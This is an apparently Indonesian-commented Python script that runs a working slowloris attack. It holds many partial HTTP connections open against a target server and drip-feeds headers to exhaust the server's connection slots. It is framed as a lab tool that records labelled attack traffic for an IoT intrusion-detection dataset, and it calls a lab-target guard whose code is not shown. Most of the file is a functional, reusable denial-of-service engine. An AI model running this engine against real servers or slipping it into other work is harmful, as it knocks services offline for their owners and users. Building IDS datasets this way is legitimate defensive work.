#!/usr/bin/env python3
"""
Slowloris (uji lab) v1.0 — perekam dataset koneksi lambat untuk IDS GARDA-IoT
=============================================================================
Membuka banyak koneksi TCP ke server HTTP korban (bawaan: ESP32 port 80) dan
menahannya tetap terbuka dengan mengirim header HTTP sepotong-sepotong secara
berkala, tanpa pernah menyelesaikan permintaan. Ini menghabiskan kuota koneksi
server — relevan untuk IoT yang batas koneksinya kecil. Dipakai untuk merekam
contoh serangan slowloris berlabel bagi IDS.

Gaya dan integrasinya sama dengan dos_attack.py:
  * registrasi klien uji ke IDS (/register-test-client) sebagai bukti atribusi,
  * label otomatis /setlabel "dos" saat mulai dan "normal" saat selesai
    (scenario berisi "slowloris-..."),
  * ringkasan per run disimpan ke runs/<run_id>.json,
  * jumlah koneksi/durasi/jeda tetesan dari command line.

Penjaga sasaran (garda_attack_common.assert_lab_target) menolak berjalan bila
sasaran bukan alamat testbed. Penjaga ini tidak bisa dimatikan lewat argumen.

=======================  HANYA UNTUK LAB TERTUTUP  =======================
Jalankan HANYA dari network namespace ids-attacker di Raspberry Pi sendiri:

  sudo ip netns exec ids-attacker venv/bin/python slowloris.py --yes
  sudo ip netns exec ids-attacker venv/bin/python slowloris.py --connections 200 --duration 120
  sudo ip netns exec ids-attacker venv/bin/python slowloris.py --dry-run   # cek saja

Tidak memerlukan root, tetapi tetap dijalankan di namespace ids-attacker untuk
isolasi dan atribusi. Jangan menembak perangkat/jaringan pihak lain. Untuk
dataset bersih, jalankan dengan IPS mati (GARDA_IPS_ENABLED=false).
=========================================================================
"""

import argparse
import random
import signal
import socket
import sys
import threading
import time
from datetime import datetime

import garda_attack_common as common

MAX_CONNECTIONS = 1000
MAX_DURATION = 3600
MAX_INTERVAL = 100


# =========================================================
# 1. BAGIAN HTTP (murni; diuji tanpa jaringan)
# =========================================================

def initial_request(path, host, rnd=None):
    """Permintaan HTTP yang SENGAJA belum selesai (tanpa CRLF CRLF penutup),
    sehingga server terus menunggu sisa header."""
    rnd = rnd or random
    nonce = rnd.randint(0, 0xFFFFFF)
    lines = [
        f"GET {path}?{nonce} HTTP/1.1",
        f"Host: {host}",
        "User-Agent: Mozilla/5.0 (GARDA-IoT lab slowloris)",
        "Accept: */*",
        "",                      # baris kosong TANPA CRLF kedua -> request belum selesai
    ]
    # Gabung dengan CRLF, tanpa menambah CRLF penutup di akhir.
    return ("\r\n".join(lines)).encode("ascii")


def keepalive_line(rnd=None):
    """Satu header tambahan untuk menahan koneksi tetap hidup."""
    rnd = rnd or random
    return f"X-a{rnd.randint(0, 9999)}: {rnd.randint(0, 999999)}\r\n".encode("ascii")


# =========================================================
# 2. PENGELOLA KONEKSI (socket_factory & jam bisa diganti utk pengujian)
# =========================================================

def log(msg):
    print(f"[{datetime.now().strftime('%H:%M:%S')}] {msg}", flush=True)


class Slowloris:
    def __init__(self, dst_ip, port, path, host_header, n_connections, interval,
                 socket_factory=None, clock=time.monotonic, sleep=time.sleep,
                 logfn=log, connect_timeout=4, poll=0.2):
        self.dst_ip = dst_ip
        self.port = port
        self.path = path
        self.host_header = host_header
        self.n = n_connections
        self.interval = interval
        self.socket_factory = socket_factory or self._real_socket
        self.clock = clock
        self.sleep = sleep
        self.log = logfn
        self.connect_timeout = connect_timeout
        self.poll = poll
        self.rnd = random.Random()
        self.socks = []
        self.opened = 0
        self.dropped = 0
        self.keepalives = 0

    def _real_socket(self):
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(self.connect_timeout)
        s.connect((self.dst_ip, self.port))
        s.settimeout(4)
        return s

    def open_connection(self):
        try:
            s = self.socket_factory()
            s.sendall(initial_request(self.path, self.host_header, self.rnd))
            self.socks.append(s)
            self.opened += 1
            return True
        except OSError:
            return False

    def ensure_connections(self):
        attempts = 0
        while len(self.socks) < self.n and attempts < self.n:
            attempts += 1
            if not self.open_connection():
                break

    def drip(self):
        """Kirim satu header tambahan ke tiap koneksi; buang yang mati."""
        alive = []
        for s in self.socks:
            try:
                s.sendall(keepalive_line(self.rnd))
                self.keepalives += 1
                alive.append(s)
            except OSError:
                self.dropped += 1
                self._quiet_close(s)
        self.socks = alive

    @staticmethod
    def _quiet_close(s):
        try:
            s.close()
        except OSError:
            pass

    def close_all(self):
        for s in self.socks:
            self._quiet_close(s)
        self.socks = []

    def run(self, duration, stop_event=None):
        """Jaga ~n koneksi terbuka selama `duration` detik, menetes tiap
        `interval` detik. Mengembalikan saat selesai/berhenti."""
        stop_event = stop_event or threading.Event()
        t0 = self.clock()
        deadline = t0 + duration
        self.ensure_connections()
        self.log(f"[START] {len(self.socks)}/{self.n} koneksi terbuka.")
        next_drip = t0 + self.interval
        while not stop_event.is_set() and self.clock() < deadline:
            if self.clock() >= next_drip:
                self.drip()
                self.ensure_connections()
                self.log(f"[DRIP] hidup: {len(self.socks)} | dibuka: {self.opened} | "
                         f"putus: {self.dropped} | tetesan: {self.keepalives}")
                next_drip = self.clock() + self.interval
            self.sleep(self.poll)


# =========================================================
# 3. MAIN
# =========================================================

def parse_args(argv=None):
    p = argparse.ArgumentParser(description="GARDA-IoT slowloris test (lab only)")
    p.add_argument("--target", default="", help="host/IP korban (bawaan: GARDA_ESP32_IP)")
    p.add_argument("--port", type=int, default=80, help="port HTTP korban (bawaan 80)")
    p.add_argument("--path", default="/", help="path HTTP (bawaan /)")
    p.add_argument("--connections", type=int, default=150,
                   help=f"jumlah koneksi yang ditahan (bawaan 150, maks {MAX_CONNECTIONS})")
    p.add_argument("--interval", type=float, default=15,
                   help=f"jeda tetesan header per koneksi, detik (bawaan 15, maks {MAX_INTERVAL})")
    p.add_argument("--duration", type=float, default=120, help="durasi total (detik), bawaan 120")
    p.add_argument("--scenario", default="", help="nama skenario untuk dataset")
    p.add_argument("--no-label", action="store_true", help="jangan panggil /setlabel")
    p.add_argument("--yes", "-y", action="store_true", help="tanpa menekan ENTER")
    p.add_argument("--dry-run", action="store_true",
                   help="cek penjaga + bangun contoh permintaan, tidak membuka koneksi")
    return p.parse_args(argv)


def validate(args):
    if not (1 <= args.port <= 65535):
        sys.exit("[CONFIG ERROR] --port harus 1..65535")
    if not (1 <= args.connections <= MAX_CONNECTIONS):
        sys.exit(f"[CONFIG ERROR] --connections harus 1..{MAX_CONNECTIONS}")
    if not (0 < args.interval <= MAX_INTERVAL):
        sys.exit(f"[CONFIG ERROR] --interval harus 1..{MAX_INTERVAL} detik")
    if not (0 < args.duration <= MAX_DURATION):
        sys.exit(f"[CONFIG ERROR] --duration harus 1..{MAX_DURATION} detik")
    if not args.path.startswith("/"):
        sys.exit("[CONFIG ERROR] --path harus diawali '/'")


def main(argv=None):
    args = parse_args(argv)
    validate(args)

    target = args.target or common.default_target()
    try:
        resolved = common.assert_lab_target(target)
    except common.LabTargetError as exc:
        sys.exit(f"[PENJAGA LAB] {exc}")
    dst_ip = resolved[0]
    host_header = target

    scenario = args.scenario or f"slowloris-{args.connections}c-{int(args.interval)}s-p{args.port}"
    run_id = common.make_run_id()

    print("=" * 65)
    print(" Slowloris (uji lab) v1.0 — perekam dataset koneksi lambat")
    print("=" * 65)
    print(f" Run ID       : {run_id}")
    print(f" Skenario     : {scenario}")
    print(f" Sasaran      : {target} -> {dst_ip}:{args.port}{args.path}")
    print(f" IDS Server   : {common.ids_server_url()}")
    print(f" Koneksi      : {args.connections} ditahan")
    print(f" Jeda tetesan : {args.interval:g} detik")
    print(f" Durasi       : {args.duration:g} detik")
    print(f" Label otomatis: {'tidak' if args.no_label else 'ya (dos -> normal)'}")
    print("=" * 65)

    if args.dry_run:
        req = initial_request(args.path, host_header, random.Random(1))
        ends_complete = req.endswith(b"\r\n\r\n")
        print("[DRY-RUN] Penjaga lab lolos. Tidak ada koneksi yang dibuka.")
        print(f"[DRY-RUN] Permintaan awal ({len(req)} byte), "
              f"{'LENGKAP (salah!)' if ends_complete else 'belum selesai (benar)'}:")
        print("          " + repr(req))
        print("          contoh tetesan: " + repr(keepalive_line(random.Random(1))))
        return 0

    try:
        token = common.read_token()
    except Exception as exc:
        sys.exit(f"[CONFIG ERROR] Token tidak terbaca: {exc}")

    if not args.yes:
        input("\nTekan ENTER untuk registrasi dan memulai pengujian...")

    client = common.IdsClient(token=token, log=log)
    if not client.register():
        sys.exit("[STOP] Registrasi gagal. Tidak ada trafik pengujian.")

    labelled = False
    if not args.no_label:
        labelled = client.set_label("dos", run_id, scenario)
        if not labelled:
            log("[WARN] Label 'dos' gagal; data tetap direkam tetapi labelnya salah.")

    engine = Slowloris(dst_ip, args.port, args.path, host_header,
                       args.connections, args.interval, logfn=log)
    stop_event = threading.Event()

    def handle_exit(sig, frame):
        if not stop_event.is_set():
            print()
            log("[STOP] Sinyal berhenti diterima. Menutup koneksi...")
            stop_event.set()

    signal.signal(signal.SIGINT, handle_exit)
    signal.signal(signal.SIGTERM, handle_exit)

    started_at = common.now_iso()
    t_start = time.monotonic()
    reg_thread_stop = threading.Event()

    def reregister():
        while not reg_thread_stop.wait(120):
            client.register(quiet=True)

    threading.Thread(target=reregister, daemon=True).start()
    try:
        engine.run(args.duration, stop_event)
    finally:
        reg_thread_stop.set()
        engine.close_all()
        if labelled:
            client.set_label("normal", run_id, scenario)

    duration = time.monotonic() - t_start
    summary = {
        "run_id": run_id, "attack": "slowloris", "scenario": scenario,
        "started_at": started_at, "ended_at": common.now_iso(),
        "duration_seconds": round(duration, 2),
        "target": f"{dst_ip}:{args.port}{args.path}",
        "attacker_ip": common.expected_attacker_ip(),
        "connections_target": args.connections, "interval_s": args.interval,
        "connections_opened": engine.opened, "connections_dropped": engine.dropped,
        "keepalives_sent": engine.keepalives, "labelled": labelled,
    }
    try:
        path = common.save_summary(summary, run_id=run_id)
        log(f"[OK] Ringkasan: {path}")
    except OSError as exc:
        log(f"[WARN] Ringkasan tidak tersimpan: {exc}")

    print("\n" + "=" * 65)
    print(" PENGUJIAN SELESAI")
    print("=" * 65)
    print(f" Run ID          : {run_id}")
    print(f" Durasi          : {duration:.2f} detik")
    print(f" Koneksi dibuka  : {engine.opened}")
    print(f" Koneksi putus   : {engine.dropped}")
    print(f" Tetesan header  : {engine.keepalives}")
    print("=" * 65)
    return 0


if __name__ == "__main__":
    sys.exit(main())
